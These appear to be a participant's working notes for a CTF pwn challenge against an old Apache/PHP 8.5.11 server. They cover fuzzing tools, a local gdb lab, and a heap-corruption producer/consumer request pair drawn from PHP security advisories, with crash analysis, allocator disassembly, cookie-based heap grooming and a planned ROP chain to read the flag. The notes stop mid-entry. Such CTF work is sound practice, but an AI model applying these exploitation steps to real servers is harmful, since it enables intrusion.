# 26 Den gode gamle web server (Pwn, 1000) - notes

Status: open, no flag yet. Instance `den-gode-gamle-web-server-8c26bda6ba880cb3-ctf.challs.challenges-nc3ctf.dk:1337`
(extend with `./bin/ctf instance 26 extend`). Flag lives in `/etc/flag.txt` per the description.

## What the service is

- Port 1337 answers **two** ways:
  - plain **HTTP/1.1** -> a Go ingress that returns `404 page not found` (19 bytes,
    `X-Content-Type-Options: nosniff`) for everything.
  - **HTTPS** (TLS, self-signed) -> the real server: `Server: Apache/2.4.66 (Ubuntu)`,
    `X-Powered-By: PHP/8.5.11`.
- Use HTTP/1.1 explicitly: `curl -sk --http1.1` (Go's client also needs the
  `TLSNextProto` map emptied to stop ALPN picking h2).
- A version-less request line gives 400, an `HTTP/0.9` line gives 505.
- Served paths (only two): `/` = `index.php` (3431 bytes of static 1998-style HTML,
  no forms, no `<?php` code, guestbook link is `href="#"`, counter is a literal
  `00001337`) and `/libphp.so` (25,712,880-byte ELF shared object, not stripped,
  built from `/usr/src/php-8.5.11`). Everything else 404s with a 378-byte page.
- Request limits: cookie value 4096 ok / 8192 -> 400; header name 8190 ok / 8191 -> 400;
  URI 8190 ok / 8191+ -> 414.

## Tools built for this challenge

- `challenges/Den_gode_gamle_web_server/tools/go/gamlefuzz` + `bin/gamlefuzz` - shaped POST/header fuzzing through Go's http
  client: `-url <https url> [-only <substr>]`.
- `challenges/Den_gode_gamle_web_server/tools/go/gamesweep` + `bin/gamesweep` - raw TLS requests built from templates where `#`
  is replaced by a repeated pad; sweeps 15 lengths x 6 pads over 19 request shapes
  (header value/name, cookie name/value/PHPSESSID, Authorization, Content-Type,
  multipart boundary/name/filename/disposition, urlencoded key/value/brackets,
  query, URI, chunked, method, Accept, Accept-Encoding). `-host <h:port> [-only x] [-pad a]`.
  Baseline response: `HTTP/1.1 200 OK`, 3632 bytes raw (3431 body + chunk framing).
- `challenges/Den_gode_gamle_web_server/tools/go/h2sweep` + `bin/h2sweep` - hand-written HTTP/2 frames (SETTINGS, split
  CONTINUATION, padded DATA). Over h2 only the **Go ingress** answers (19-byte 404),
  so h2 is not the pwn surface.
- `cmd/probe` + `bin/probe` - parallel path scanner; wordlists `tmp/paths.txt`,
  `tmp/paths2.txt`, `tmp/paths3.txt` (old-school names, all 404 except the two above).

## Findings so far

- Extensions in `libphp.so` are all stock (ctype, date, dom, fileinfo, filter, hash,
  iconv, json, lexbor, libxml, mbstring, opcache, openssl, pcre, pdo, pdo_sqlite,
  phar, zlib, posix, random, reflection, session, simplexml, spl, sqlite3, tokenizer,
  uri, xml, xmlreader, xmlwriter). No nisse/jul/oenske-named functions and no Danish
  strings in `.rodata`, so no obviously custom extension.
- `nm -D` exports 4495 symbols, all recognizable PHP/lexbor names.
- Classic copiers used: `strcpy`, `strncpy`, `stpcpy` (plus `memcpy`/`memmove`). Only
  five functions call `strcpy`/`stpcpy`: `zend_yytnamerr`, `xml_characterDataHandler`,
  `php_stream_display_wrapper_errors`, `php_sha256_crypt_r`, `pdo_parse_params`,
  `yysyntax_error`, `__php_stpncpy`, `php_fopen_primary_script` - none looks planted.
- Functions that both read `apr_table_get` and copy: `zif_apache_getenv`,
  `zif_apache_note`. `zif_apache_note` writes the value into Apache's note table with
  `memcpy` using a length from `strlen` of a **fixed 256-byte** request-derived buffer;
  `zif_apache_getenv` copies `r->uri` similarly. These are the strongest candidates for
  a "long value overflows a fixed buffer" bug, but they only run when PHP code calls
  them, and `index.php` calls nothing.
- `multipart_buffer_read` uses a `0x1400` (5120) buffer with `fill_buffer`/`next_line`,
  `rfc1867_post_handler` has a 0x1000 frame: both look like stock sizes.
- Length sweep over the 19 shapes (1..4095, six pad alphabets) produced only the
  expected 200/3632, plus 400s for oversized headers/cookies and 414 for long URIs.
  No reset, no 500, no size change found yet.

## CVE leads, verified against the advisory (01.12, ~11:35)

`web_fetch` of `https://api.github.com/repos/php/php-src/security-advisories/GHSA-6wmf-4rv5-p3rp`
gives the full CVE-2026-109619 text (fixed in PHP 8.5.12 together with
CVE-2026-109618 / GHSA-w8hw-w9fx-j79w, "Avoid state corruption via bailout"):

- Request-owned state (error, session, object, extension) lives in worker globals and
  must be reset before the request heap is freed. A fatal error - parse or compile
  failure, uncaught error, failed `require`, `Maximum execution time exceeded`, or
  memory exhaustion - abandons the operation before its reset, so the global keeps a
  pointer into freed memory.
- Exploitation needs a **producer** (stores request-owned state, then fatals) and a
  **consumer** (a later request that reads that global before normal initialization).
- Two confirmed consumers before normal initialization: **INI diagnostics** (a warning
  or deprecation while applying `.htaccess` / `php_value` settings, which mod_php
  applies before `php_request_startup()`) and **session upload progress**
  (`PHP_SESSION_UPLOAD_PROGRESS`), which reaches session and decoder state early and is
  on by default with no `session_start()` needed.
- Strongest demonstrated producer: OOM during input processing, with the fatal-error
  backtrace state published. `fatal_error_backtraces=0` and
  `session.upload_progress.enabled=0` are the mitigations, so the challenge probably
  leaves both on.
- With mod_php both producer and fatal can happen during multipart startup, which is
  exactly the shape worth pairing here.

## New tools for this challenge (01.12)

- `challenges/Den_gode_gamle_web_server/tools/go/bigsweep` + `bin/bigsweep` - producer plus repeated consumers over one TLS
  connection with SNI, bodies built per shape: `-mode
  urlenc|multipart|progress|fields|deep|vars|keylen|namelen|fnamelen|boundary|disposition
  -from N -to N -factor F -consumers K -probe`. Reports `prod <status> <bytes>` and
  flags `ANOMALY#n` when a consumer answers other than `200 3431`.
- `challenges/Den_gode_gamle_web_server/tools/go/bndsweep` + `bin/bndsweep` - multipart boundary length sweep; a failed consumer
  is re-checked on a fresh connection, so a dead worker is told apart from a rejected
  request.
- `challenges/Den_gode_gamle_web_server/tools/go/chunkoom` + `bin/chunkoom` - chunked producer (so Apache drains the body even
  after PHP bails) with consumers pipelined on the same connection: `-from -to -factor
  -chunk -progress -sess -consumers`.

## Measured request behaviour (instance 8c26bda6ba880cb3, port 1337)

- Baseline every shape: `200`, body 3431 bytes (3632 raw with chunk framing).
- `urlenc` single value: 1 MiB..1.6 GiB all `200 3431`; 2 GiB fails mid-write with
  `broken pipe` - the worker stops reading, which is the bailout signature.
- `fields` (many small urlencoded fields): 400 MB fine, 1.6 GB `broken pipe`.
- `multipart` single part: 2 MiB..512 MiB fine.
- Boundary length: up to 7675 fine, **8184 and above answer `400` (397 bytes) and close
  the connection**; a fresh connection right after still gets `200 3431`, so the worker
  survives - that is a request-rejection limit, not a crash.
- Path probe: `/.htaccess` and `/server-status` answer `403` (381 bytes, so a `.htaccess`
  really exists - the INI-diagnostic consumer is available), everything else `404`
  (378 bytes). Through the ingress on 443 the same paths give `404 text/html;
  charset=utf-8`, i.e. the Go ingress answers those.
- `zif_apache_getenv` disassembly confirms the earlier correction: it does
  `apr_table_get` on `r->subprocess_env`, `strlen`, `_emalloc(len+0x20)`, `memcpy` - a
  heap allocation, not a fixed 256-byte stack buffer, so it is not the overflow itself.
- `rfc1867_post_handler` frame: `sub $0x1000` then `sub $0x5b8`, calls `next_line`,
  `fill_buffer`, `strstr`, `strchr`, `strpbrk`, `zend_spprintf`, and the
  `php_rfc1867_callback` / `php_rfc1867_encoding_translation` / `php_rfc1867_get_detect_order`
  function pointers - stock sizes, but this is the function the upload-progress
  producer runs through.

## Next probes

1. `chunkoom` across the 1.0-1.25 GiB band with `-consumers 3` to find the size where
   the write completes and the consumer still answers: that size is the OOM producer,
   and any consumer other than `200 3431` marks the exploitable pairing.
2. Then vary the consumer: upload-progress name length, `PHPSESSID` length and charset,
   and multipart part count, since those are the fields the early session consumer
   reads.
3. Only after a reproducible anomaly: characterise the offset and build ROP against
   `libphp.so` (`execve@plt` style gadgets will have to come from `libphp.so` itself -
   it is PIE, so a crash that leaks a pointer is worth chasing first).

## Open ideas

1. Make PHP execute something: try `AutoPrepend`-style inputs, `?`-query with
   `$_GET`, and paths with a matrix suffix (`/index.php/x/y`, `%2e%2e`), which change
   `r->uri` / PATH_INFO - the `zif_apache_getenv`/`apache_note` 256-byte buffers are
   then reachable if any per-request PHP runs.
2. Check whether the ingress re-uses one Apache child per connection: if a crash is
   silent (worker restarts, same 200), look for a size change in the *second* request
   on the same TLS connection.
3. Consider the PHP session extension: `PHPSESSID` is parsed by
   `ps_valid_sid_func`/`php_session_get_cookie`, a good place for a fixed sid buffer.
4. If a crash appears: characterise the offset by a length search, then build ROP
   against `libphp.so` (PIE - leak a pointer through the crash, or use a fixed base if
   the child restarts with the same mapping).

## Results 01.12 (afternoon): request ceiling and consumer matrix

| mode | largest clean size | first broken pipe |
|---|---|---|
| urlenc single value | 1.6 GiB | 2.0 GiB |
| fields (n = size/19) | 1.6 GB | 1.6 GB |
| multipart single part | 1.2 GiB | - |
| chunked (`chunkoom`) | 1.047 GiB `200 3431` | ~1.2 GB |

The request buffer tops out near 1.1-1.2 GiB, and no size in that band left a trace: 27
consumers across the sweeps all answered the same `200 3431` (`sha=865d9a2f3a09e5bd`).
Consumer matrix at 1015000000 bytes with the upload-progress pair on a fresh connection
(`-progname`/`-progval` = field-name/value lengths, 3 pipelined consumers): 12/8, 25/64,
60/64, 25/4000, 200/200 - all `200 3431`. Also clean: multipart name, filename, key and
disposition 64..4096, boundary 128..8192 (8184+ answers `400 397`, a header-size limit,
worker survives), 500..32768 file parts, 1000..64000 plain fields.

`bin/pathsweep` over one keep-alive connection: only `/` and `/index.php` serve the page;
`/.htaccess` and `/server-status` give `403` (381 bytes, so a `.htaccess` really exists),
everything else `404` (303 bytes with `iso-8859-1`). Paths answered by the Go ingress are
`404` with `charset=utf-8` (378 bytes). The page is static - it reflects nothing - so a
consumer anomaly is only visible as a status, length or hash change.

Only `zif_apache_note` and `zif_apache_getenv` pair `apr_table_get` with `memcpy`, both
into `_emalloc`'d heap, so no fixed stack buffer there. Stock extensions.

Remaining ideas: `PHPSESSID` length sweep at the ceiling, the INI-diagnostic consumer
through `/.htaccess`, and ROP against PIE `libphp.so` once a crash leaks a pointer.

## Brief and tip (from the challenge page)

Nisserne har ligget i hi under loftet i julekælderen siden sidste jul - the server
missed its patches. "Da serveren jo er gammel, kender den ikke til HTTP/2" - fetch with
wget or disable HTTP/2 in the browser. **TIP: serveren stiller `libphp.so` til rådighed
via web endpointet `/libphp.so`. Flaget ligger i `/etc/flag.txt`.**

That matches what was measured: `/` serves the static page, `/libphp.so` serves the
25712880-byte unstripped ELF built from `/usr/src/php-8.5.11`, everything else 404s. The
local copy is `challenges/Den_gode_gamle_web_server/work/libphp.so`, disassembled to
`tmp/libphp.asm` (1627121 lines). `php_request_startup` is at file offset `0x63d6c0`.

So the intended route is: overflow a fixed stack buffer in this libphp build, then ROP
inside `libphp.so` (PIE) to `open`/`read` `/etc/flag.txt` and get it into the response.

## 01.12 evening: local lab (the fast path)

The shipped `work/libphp.so` runs locally, so producer/consumer iteration no longer
costs seconds per gigabyte over TLS.

Built locally:
- `tmp/httpd-lab/` - Apache httpd 2.4.66 (same version as the remote) + APR 1.7.6 +
  APR-util 1.6.3, from `tmp/httpd-src/`. Sources: archive.apache.org. Built with
  `--enable-so --with-mpm=prefork --enable-mods-shared="authz_core authz_host dir mime alias unixd"
  --disable-ssl --disable-md --disable-cgid --disable-cgi` (mod_ssl and mod_md fail to
  compile against OpenSSL 3 on this host; TLS is not needed locally).
- `tmp/lab/httpd.conf` - loads the challenge module as
  `LoadModule php_module .../work/libphp.so` (PHP 8 names it `php_module`, so `LoadFile`
  is wrong: it leaves `php_value` unknown and every request 500s).
- `tmp/lab/gdb.conf` - same on port 8138, one prefork worker
  (`StartServers 1 MinSpareServers 0 MaxSpareServers 0`), driven by `tmp/lab/run-gdb.sh`,
  which restarts after each crash and prints backtrace, registers and stack.
- `tmp/payload-1g.bin` - cached 1 GiB filler, avoids regenerating bodies.
- `challenges/Den_gode_gamle_web_server/solver/labfuzz` -> `bin/labfuzz` - plain-HTTP producer/consumer driver. Modes
  `urlenc|multipart|progress|fields`, `-cmode get|progress|multipart` for the consumer,
  `-size -consumers -repeat -pairs -progname -progval -partlen -delim -path`.

Fidelity check against the remote: `GET /` gives `200 3431 text/html; charset=UTF-8` with
sha256 prefix `865d9a2f3a09e5bd`, and `/libphp.so` gives the same 25,712,880 bytes.

Local differences to keep in mind (Apache/PHP defaults, not the binary):
- Default `LimitRequestBody` is 1 GiB: above that Apache answers `413 356` and drops the
  connection, so it is set to 0 locally.
- `fields` mode over `max_input_vars` gives a warning page, `200 3606` (sha `d498d9257939e153`).
- `urlenc` at exactly 1 GiB gave `200 156` (sha `65d2f6bfac2b9c1f`).
- `.htaccess` in the lab currently sets display_errors, error_reporting, memory_limit 512M,
  post_max_size/upload_max_filesize 3G and the upload-progress keys.

## 01.12 evening: what the advisory says to aim at

From GHSA-6wmf-4rv5-p3rp (CVE-2026-109619) and GHSA-w8hw-w9fx-j79w (CVE-2026-109618),
"Avoid state corruption via bailout", fixed in PHP 8.5.12:

- Producer: an operation that publishes request-owned state into worker globals and is
  interrupted before its reset. Fatal errors (parse/compile failure, uncaught error,
  failed require, max execution time) or OOM after the state was published.
- Consumers that run before `php_request_startup()`: INI diagnostics from `.htaccess`
  `php_value`, and session upload progress. Upload progress is on by default and needs no
  `session_start()` and no INI, so it works against the remote regardless of `.htaccess`.
- The confirmed mod_php RCE uses `fatal_error_backtraces` (on by default in 8.5) as the
  producer: fatal error reporting stores backtrace state and always misses its reset.
- Mitigations to check on the remote if the flag does not appear:
  `fatal_error_backtraces=0` kills the backtrace producer;
  `session.upload_progress.enabled=0` kills the early session producer and consumer.

Consequence for the sweep: the producer and consumer must BOTH be multipart with a
progress field, because that is what publishes and then reads the session/decoder state.
Earlier sweeps paired non-multipart producers with GET consumers, which cannot show it.

## 01.12 evening: producer/consumer verdicts, local and remote

Same request pair against the local lab (port 8137/8138, plain HTTP) and the instance
(TLS, chunked), so a local result predicts the remote one.

Producer = `-mode mix`: multipart with a `PHP_SESSION_UPLOAD_PROGRESS` field **and** one
large in-memory field. A file part alone spills to a temp file and never fatals, so the
second field is what makes the producer fatal. Consumer = multipart with only the
progress field, pipelined on the same keep-alive connection (`-cmode progress`).

| shape | local | remote |
| --- | --- | --- |
| mix producer ~1.0 GB + progress consumer | producer `200 154` (OOM page), consumer `200 3431` or EOF | - |
| mix producer 900 MB / 1.0 GB, chunked | - | producer `500` with a **0-byte** body, first consumer EOF |
| mix producer 1.1-1.3 GB, chunked | - | `broken pipe`: Apache stops reading early |
| mix producer 1073741824 | - | `413 0` |
| repeat of the 900 MB pair | - | once ordinary: producer `200 3431`, six clean GET consumers |

The `500` with an empty body plus a dropped consumer connection is the remote sign of the
state-corruption pair. It is not yet shown stable: one repeat returned the normal page and
six clean consumers, so worker state is not fully deterministic. Three identical runs are
still needed before treating it as reliable.

## 01.12 evening: crash signature and what is controllable

`tmp/lab/one2.sh` runs one pair under `setarch -R` gdb (ASLR pinned) against a single
prefork worker and dumps the stop: `tmp/lab/gdbcmd` prints backtrace, registers and
`x/Ngx` around `$rdi`/`$rax`/`$rsp`. The command file must run before `continue`; after
the parent is killed the selected thread changes and the backtrace becomes useless.
The runner also removes the stale `tmp/lab/httpd2.pid`, otherwise the next httpd reports
`httpd (pid N) already running` and every request is refused.

Consistent signature, all sizes tried from 0.98 to 1.047 GB with a 16-byte progress name:

```
#3 zend_mm_panic        libphp.so   (message: "zend_mm_heap corrupted")
#4 _emalloc_56.cold     libphp.so
#5 _zend_new_array_0    libphp.so
#6 php_default_treat_data
#7 php_auto_globals_create_cookie
#8 zend_activate_auto_globals
#9 php_hash_environment
#10 php_request_startup
#11 php_handler         sapi/apache2handler
```

So the consumer dies building `$_COOKIE` from worker state the producer left behind, which
is the expected shape of GHSA-6wmf-4rv5-p3rp plus GHSA-w8hw-w9fx-j79w.

Not controllable yet: no register holds filler bytes. Fifteen runs in `tmp/regsweep.log`
(producer size 260-340 MB, progress name 8/16/24) produced fifteen crashes and zero
`0x6e6e...` or `0x7676...` register values. The crash is the allocator noticing a corrupted
free list, so the value it dies on is a heap pointer, not request text.

Open item for the ROP chain: find the run where a register or a stack slot holds filler
bytes, which is the evidence of control over the freed request-owned buffer. Levers to turn
next: progress name length (8-64), progress value length, producer size in 5 MB steps
across the fatal threshold, and extra intermediate allocations before the consumer to groom
the heap so the freed chunk is refilled with request data.

## 01.12 evening: pinned addresses and the reliable recipe

`setarch -R` gives fixed load addresses, so a chain can be built with absolute addresses:

- `libphp.so` base `0x7ffff3a00000` (extent `0x7ffff3a00000`-`0x7ffff5163000`, 25 MiB).
  Known offsets add to this base, for example `php_request_startup` at `+0x63d6c0`.
- `libc.so.6` base `0x7ffff7a00000`, `libssl.so.3` at `0x7ffff5f5e000`,
  Apache's own modules under `0x7ffff7d...`.

`tmp/lab/one2.sh <progname> <progval> <size> [cmode] [sessid]` runs one pair under that
pinned base and dumps backtrace, registers and stack. `tmp/lab/gdbcmd` also runs
`info sharedlibrary`, which is where the map above came from.

Reliable crash recipe, reproduced 15 of 15: producer `-mode mix` at **300 000 000** bytes
with a **16-byte** progress name and a **64-byte** progress value, consumer multipart with
only the progress field, same connection, same `PHPSESSID`. `memory_limit` 512M in the lab
`.htaccess` is what makes the producer fatal at that size, so the size is a property of the
lab's INI, not of the bug. At 1.0 GiB the same pair crashes only about half of runs, so
prefer 300 MB locally and keep the remote pair at its own 900 MB to 1.0 GB window.

Cookie length does influence the consumer's fate: with the 1.0 GiB pair, `PHPSESSID`
lengths 8, 24, 48 and 192 crashed while 96 did not. That is consistent with the cookie
string being the request-owned buffer the corrupted state points into, which is the handle
grooming should use.

## 01.12 evening: two read primitives tested, both clean

Both tested locally against the shipped module, producer then consumer on one connection:

- Session hash: a consumer running `session_start()` and dumping `$_SESSION` after the
  producer fatals shows no `upload_progress_*` entry from the producer. Stale session state
  is not readable this way, so it is not (yet) a leak.
- INI persistence: directories `a/` and `b/` carry different `php_value` sets, including
  `date.timezone` and `auto_prepend_file`. A consumer in `b/` reports `b/`'s values after a
  fatal producer in `a/`, so the INI state does reset between requests.

So the crash, not a leak, is the primitive to build on: control has to come from the
allocator walking a corrupted free list, which is where the filler-byte hunt continues.

## 01.12 evening: core file for offline work

`tmp/lab/gdbcmd` now ends with `generate-core-file .../tmp/lab/core.crash`, so a crash
leaves a 180 MB core that can be read at leisure with no timing pressure:

```sh
timeout 240 gdb -batch -q --ex 'set auto-load safe-path /' --ex 'bt 8' \
  --ex 'info registers rdi rsi rdx rcx rax rbx rbp rsp' --ex 'x/24gx $rsp' \
  tmp/httpd-lab/bin/httpd tmp/lab/core.crash
```

The abort is `zend_mm_panic` reached from `_emalloc_56.cold` inside `_zend_new_array_0`.
The low frames are `.cold` and optimised, so `info args` and `info locals` come back empty
there and the useful register state sits in frame 3 and above. Stack pointer
`0x7fffffffd540`, the ordinary request stack. No filler word (`n`, `v` or `q` repeated) has
appeared in a register or the first stack words yet: the allocator dies on heap pointers,
so the next step is to groom the bin so a freed chunk is refilled with request bytes before
the consumer's `_emalloc` walks it.

## 01.12 evening: remote response table, chunked mix producer (TLS, one connection)

| producer size | producer | first consumer |
| --- | --- | --- |
| 900 MB | `500`, 0-byte body | connection dropped (EOF) |
| 1.0 GB | `500`, 0-byte body | connection dropped |
| 1.1-1.3 GB | broken pipe on send | not reached |
| 1073741824 | `413`, 0-byte body | - |

The `500` with an empty body is what the remote does when the worker dies mid-response;
older non-chunked runs printed the 154-byte memory-exhausted page instead. One repeat of
the 900 MB pair with GET consumers behaved normally (`200 3431` producer, six clean
consumers), so that anomaly is 2 of 3 so far and not yet proven stable.

## 01.12 evening: which bucket corrupts, and what the sweeps say

`objdump -d --start-address=0x1c51f0 --stop-address=0x1c5290 work/libphp.so` shows every
`_emalloc_N.cold` block is three instructions: `push %rax`, `lea <msg>(%rip),%rdi`,
`call zend_mm_panic`, and all of them load the **same** message at file offset `0x824a57`
("zend_mm_heap corrupted"). So the message is generic and carries no detail, but the label
that contains the faulting `rip` does identify the size class. Our `rip`
(`base+0x1c5274`) falls in `_emalloc_64.cold`, so the allocation that dies asks for **64
bytes**, which is exactly the `zend_array` header `_zend_new_array_0` allocates. That makes
the 64-byte bucket the grooming target, and a 63-byte string is what lands in it
(`estrdup` asks for `len+1`).

Sweeps at the reliable 300 MB recipe, one producer/consumer pair per run:

- Cookie (`PHPSESSID`) length 8, 16, 24, 48, 96, 192: all six crash. Unlike the 1.0 GiB
  pair, where length 96 survived, at 300 MB the crash is insensitive to cookie length.
- Progress value length 56, 60, 62, 63, 64, 65, 72: all seven crash. The producer's
  154-byte response hash changes in steps - one value for 56-63, another for 64-65,
  a third for 72 - so the fatal happens in different code depending on the bucket the
  progress string lands in. That is the cleanest evidence so far that the progress string's
  allocation class drives the corruption.

Both logs are kept: `tmp/lab/sesssweep.log`, `tmp/lab/binsweep.log`.

gdb plumbing that works, learned the hard way: gdb must log to its own file
(`set logging file ...` plus `set logging enabled on`), because output written through the
runner's pipe is lost when the prefork parent is killed to let gdb finish. Pending
breakpoints by name do not resolve under `set follow-fork-mode child`, so live allocator
registers have to come from the core file instead.

## 01.12 evening: grooming knobs and the two PHP limits that bound them

`bin/labfuzz` gained a groomed producer: `-groom N -groomlen L -groomchar C` inserts N
small in-memory multipart fields between the upload-progress field and the big field, so a
chosen size class is filled with request bytes immediately before the fatal. `tmp/lab/one2.sh`
passes any extra flags through `EXTRA`.

Two PHP 8.5 defaults bound how many fields can be groomed, both visible in the response body:

- `max_input_vars` 1000: with 1000 groom fields the big field is the 1001st input variable
  and is dropped, so the producer answers `200 3604` and never fatals.
- `max_multipart_body_parts` 1020: with 2000 groom fields only the first ~1020 parts are
  parsed, so again the big field is not read and the pair is clean (`200 3798`).

The usable window is therefore up to about 998 groom fields. At 4, 64 and 500 the pair still
crashes; at 1000 and 2000 it does not.

The producer's 154-byte fatal page does **not** act as an oracle for allocator state: its
text is `Allowed memory size of 536870912 bytes exhausted (tried to allocate 299936920
bytes) in Unknown on line 0`, so the only thing that varies with the groom count is the byte
count of the big field, which shrinks by the groom bytes. Do not read different response
hashes as different fatal sites.

Also confirmed: an all-`A` progress value plus an all-`A` 63-byte cookie still crashes with
the same `zend_mm_panic` backtrace, so the popped free-list pointer is not simply taken from
the progress string in that configuration.

## Next actions for challenge 26

1. Prove control locally: groom the bin by varying progress name length 8-64, progress
   value length, producer size in 5 MB steps across the fatal threshold, and `PHPSESSID`
   length, watching for a register or stack word holding filler bytes.
2. With control shown, build the chain inside `libphp.so` at base `0x7ffff3a00000`
   (`open`/`read`/`write` on `/etc/flag.txt`, or `execve("/bin/sh")`) and prove the flag
   text appears in the local response body.
3. Send the identical `bin/labfuzz -tls -chunked -mode mix -cmode progress` pair to the
   live instance, then `./bin/ctf submit 26 'NC3{...}'`.

## 01.12 late: the core says 56 bytes and the cookie array, not 64 and progress

`gdb -batch -ex bt ./tmp/httpd-lab/bin/httpd tmp/lab/core.crash`
(with `set auto-load safe-path /`) finally unwound the saved core:

```
#2 abort
#3 zend_mm_panic                        (libphp.so base 0x7ffff3a00000)
#4 _emalloc_56.cold   rip base+0x1c5274
#5 _zend_new_array_0
#6 php_default_treat_data
#7 php_auto_globals_create_cookie
#8 zend_activate_auto_globals
#9 php_hash_environment
#10 php_request_startup
#11 php_handler
```

Two corrections to the model above:

1. The dying allocation asks for **56 bytes**, so the corrupted bin is the 56-byte one, not
   the 64-byte one. The `_emalloc_N.cold` label under the `rip` is the size class, and this
   core's label is `_emalloc_56`.
2. The allocation is the **lazily built `$_COOKIE` array of the consumer request**, reached
   from `php_request_startup`. So the closest attacker-controlled allocations are the
   consumer's cookie pairs, which `php_default_treat_data` estrndup's, not the producer's
   upload-progress field. Grooming should target cookie strings.

Registers at the abort are only the `abort()` bookkeeping (`rdi=rsi=rbx=0x120` = tid 288,
`rdx=rbp=6` = SIGABRT), so the interesting values are in frame 4/5, not in the top frame.

### New lever: filler cookie pairs
`challenges/Den_gode_gamle_web_server/solver/labfuzz`/main.go` gained `-ckgroom N -cklen L -ckchar C -ckname P`, which sends N
`name=value` pairs before `PHPSESSID` in every request, so a chosen allocator bin is refilled
with request text right before the fatal array. Rebuilt into `bin/labfuzz`.

First matrix at the reliable recipe (size 314572800, `-cmode progress`, 3 consumers, session
`cktest01`, progname 16 x, progval 63 y, 8 filler pairs), 2 reps per length, `c0 ERR
unexpected EOF` = crash:

| cklen | result |
|-------|--------|
| 0 (none) | clean, clean |
| 16 | clean, clean |
| 20 | clean, **crash** |
| 24 | **crash**, **crash** |
| 28+ | running |

That the crash rate moves with cookie value length is the first evidence pointing at the
cookie path the core named. `zend_string` asks for about `len + 25` bytes, so values of
roughly 24-31 characters are the model's prediction for the 56-byte bin.

### Also corrected
`-groom 500 -groomlen 63` is not a good recipe: ten clean runs in a row under `one3.sh`.
The two earlier "crashes" at that setting were taken while a stale gdb-traced server still
owned port 8138, so they were measuring a different process state. `tmp/lab/one3.sh`
(from `challenges/Den_gode_gamle_web_server/work/one3.sh`) is the per-run runner: it kills the
stale `httpd2.pid`, writes its own gdb log per tag, and dumps `bt 10`, registers, 48 stack
words and memory at `rdi`/`rsi`.

## Free-list model from the disassembly (round 3)

`_emalloc_56` at libphp offset `0x6b1830` is the allocation that dies, and its
instructions say exactly what is compared:

```
6b1834  mov  0x10aa4cd(%rip),%rdi      # alloc_globals (0x175bd08)
6b183b  mov  (%rdi),%edx ; test       # huge/normal variant
6b1841  mov  0x10(%rdi),%rax           # free-list offset
6b1845  mov  0x18(%rdi),%rdx           # segment end
6b1849  add  $0x38,%rax                # 56-byte bucket step
6b185c  mov  0x58(%rdi),%rdx           # free_slots[7] head  <- the chunk we pop
6b1865  mov  (%rdx),%rcx               # next head          <- user+0x00
6b186d  mov  0x30(%rdx),%rax           # obfuscated copy    <- user+0x30
6b1871  xor  0x20(%rdi),%rax           # heap cookie
6b1875  bswap %rax
6b1878  cmp  %rax,%rcx
6b187b  jne  1c5267 <_emalloc_56.cold> # -> zend_mm_panic("zend_mm_heap corrupted")
6b1881  mov  %rcx,0x58(%rdi)           # free_slots[7] = next head
6b1885  mov  %rdx,%rax ; ret           # allocation = the popped chunk
```

So the allocator keeps the free-list pointer twice in the freed chunk: plainly at
`user+0x00` and obfuscated (`^= heap cookie`, byte-swapped) at `user+0x30`. The abort is
the comparison of those two. For a freed 56-byte `zend_string` the plain word is
`refcount|flags` (usually `0x0000000100000001`) and `user+0x30` falls inside `val[24..32]`,
which is why the value length decides whether the crash happens at all.

Consequences for the exploit:

- The `-cklen` window that crashes (about 20 to 31, peak at 24) is the set of value
  lengths that put our bytes across `user+0x30` in the 56-byte bucket. Confirmed by the
  length matrix and by the fact that the tail bytes change the crash rate.
- To steer where the next 56-byte allocation lands we need the plain word at `user+0x00`,
  not the obfuscated one. For a string that word is `refcount|flags`, so the useful
  candidate is a freed chunk whose first word is a pointer we set, e.g. the `Bucket`
  array (`arData`) of a small array, where the first word is a `zend_string *`.
- Both words sit inside the 56 bytes the allocator hands to `_zend_new_array_0`, which
  also writes `pDestructor` and `arData` - the two pointers that turn this into a write
  primitive once the chunk address is ours.

`-ckhead` was added to `labfuzz` (writes hex bytes at the head of the last filler value)
alongside `-cktail`. Rates measured at `-ckgroom 8 -ckchar B`, 5 reps, `-cklen 24` unless
noted: none 4/5, tail `41..` 1/5, tail `43..` 2/5, tail `01..` 5/5, tail `48..` 5/5,
tail `ff..` 4/5, tail `0000000000000041` 5/5; at `-cklen 176` head `none` 2/5, head
`0a0b0c0d0e0f1011` 5/5. All aborts are `SIGABRT` at the same site, so no tail or head
value so far changes the failure mode into a `SIGSEGV`, which is what a fully controlled
chunk pointer would do.

Tools added: `challenges/Den_gode_gamle_web_server/work/tailtest.sh`, `plainfuzz.sh`
(drives port 8137 and keeps the core), `tailrate.sh` (crash rate per tail) and
`chunkpeek.py` (find a byte pattern in a core and print the words around it; accepts
`hex:` prefix). `one3.sh` now also dumps memory at `rbx` and `*rbx`.


## 2026-12-01 - refcount-as-chunk-pointer test result (groomed 24-byte cookies)

Lab: `sh tmp/lab/start-core.sh` (Apache 2.4.66 + PHP 8.5.11 `work/libphp.so`, `gdb.conf`,
`Listen 127.0.0.1:8138`, `PidFile ./tmp/lab/httpd2.pid` - remove that
file before a restart or httpd says "pid 2 already running").

Probe:

```sh
./bin/labfuzz -host 127.0.0.1:8138 -ckgroom 8 -ckchar B -cklen 24
```

Result: producer answers 200, first consumer gets `unexpected EOF`, and the log records

```
[core:notice] AH00051: child pid 247 exit signal Segmentation fault (11)
```

That is a **SIGSEGV**, not the usual `zend_mm_panic` SIGABRT, so the groomed 24-byte filler
cookies push the corruption further than a bucket mis-size. Backtrace from
`tmp/lab/gdb-bt.log` (`gdb -batch -ex 'set follow-fork-mode child' -ex run -ex bt`):

```
#0 zend_restore_ini_entry_cb
#1 zend_ini_deactivate
#2 zend_deactivate
#3 php_request_shutdown
#4 php_handler
#5 ap_run_handler (r=0x555555916ed0) at config.c:169
```

Registers at the fault: `rdi = rax = 0x5555558003df` (heap pointer, not 8-byte aligned),
`rsi = 0x4020087800`, `rdx = 0x1000`, `rbx = 0x7ffff700b120`, `rsp = 0x7fffffffc690`.

Reading: the crash is at request shutdown, while the per-request ini entries are restored, and
the entry pointer is an unaligned heap address. So whatever the groomed cookie overwrote is
still reachable through the request's shutdown path, which fits the refcount-word-used-as-a
pointer model rather than a plain hash collision. Next: dump the `$_COOKIE` bucket for this
exact probe and compare the corrupted word against the refcount field of the neighbouring
chunk.

## 2026-12-01 late - the corrupted word is a one-byte displacement, and it is deterministic

`tmp/lab/one4.sh <tag>` (new) runs one exchange under `setarch -R` gdb with the labfuzz
command line taken verbatim from `$ARGS`, and now dumps the allocator state at the stop:
the `zend_mm_heap` pointer from `alloc_globals`, its 12 words, `free_slots[7]` at `heap+0x58`,
